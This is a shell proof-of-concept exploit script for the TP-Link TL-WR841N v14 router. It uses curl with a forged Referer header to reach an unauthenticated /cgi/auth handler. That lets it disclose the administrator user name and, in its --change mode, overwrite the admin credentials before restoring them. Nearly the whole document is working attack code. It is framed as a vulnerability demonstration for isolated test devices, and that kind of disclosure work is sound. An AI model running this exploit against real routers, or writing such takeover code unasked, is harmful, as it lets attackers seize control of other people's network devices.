#!/bin/sh
# TL-WR841N v14 - unauthenticated administrative credential modification via /cgi/auth
#
# Usage:
#   ./poc.sh <host>            non-destructive checks (state read, user-name disclosure,
#                              wrong-password probe showing the handler is reached without a session)
#   ./poc.sh <host> --change   additionally performs the credential write on an isolated test
#                              device and restores the original values afterwards
#
# Requirements: sh, curl.  The client must be able to reach the router's web port.
# The handler requires a Referer header that starts with "http://<device-address>".

HOST="${1:-192.168.0.1}"
MODE="${2:-check}"
BASE="http://${HOST}"
HDR="Referer: ${BASE}/"

req() { # $1 = act, $2 = description, $3.. = attribute lines
  act="$1"; desc="$2"; shift 2
  n=$#
  {
    printf '[%s#0,0,0,0,0,0#0,0,0,0,0,0]0,%s\r\n' "$desc" "$n"
    for line in "$@"; do printf '%s\r\n' "$line"; done
  } > /tmp/tlwr841n_req.$$
  curl -s -m 10 -H "$HDR" -H 'Content-Type: text/plain' \
       --data-binary @/tmp/tlwr841n_req.$$ "${BASE}/cgi?${act}"
  rm -f /tmp/tlwr841n_req.$$
}

echo "[*] reading MULTIMODE.First_login (state that opens the gate)"
req 1 MULTIMODE First_login | sed 's/^/    /'

echo "[*] unauthenticated administrator user name disclosure"
OUT=$(req 8 /cgi/auth 'x=1')
echo "$OUT" | sed 's/^/    /'
NAME=$(echo "$OUT" | sed -n 's/.*var curName="\([^"]*\)".*/\1/p')

echo "[*] wrong-password probe (no session, no cookie):"
req 8 /cgi/auth 'oldPwd=definitely-not-the-password' 'name=probe' 'pwd=probe' | sed 's/^/    /'

if [ "$MODE" = "--change" ]; then
  echo "[*] WARNING: performing the credential write on $HOST (test device only)"
  echo "[*] old administrator name: ${NAME:-admin}"
  echo "[*] change request (oldPwd=admin name=pwned pwd=NewPass123):"
  req 8 /cgi/auth 'oldPwd=admin' 'name=pwned' 'pwd=NewPass123' | sed 's/^/    /'
  echo "[*] read-back:"
  req 8 /cgi/auth 'x=1' | sed 's/^/    /'
  echo "[*] restoring the original credentials"
  req 8 /cgi/auth 'oldPwd=NewPass123' "name=${NAME:-admin}" 'pwd=admin' | sed 's/^/    /'
  echo "[*] read-back after restore:"
  req 8 /cgi/auth 'x=1' | sed 's/^/    /'
fi
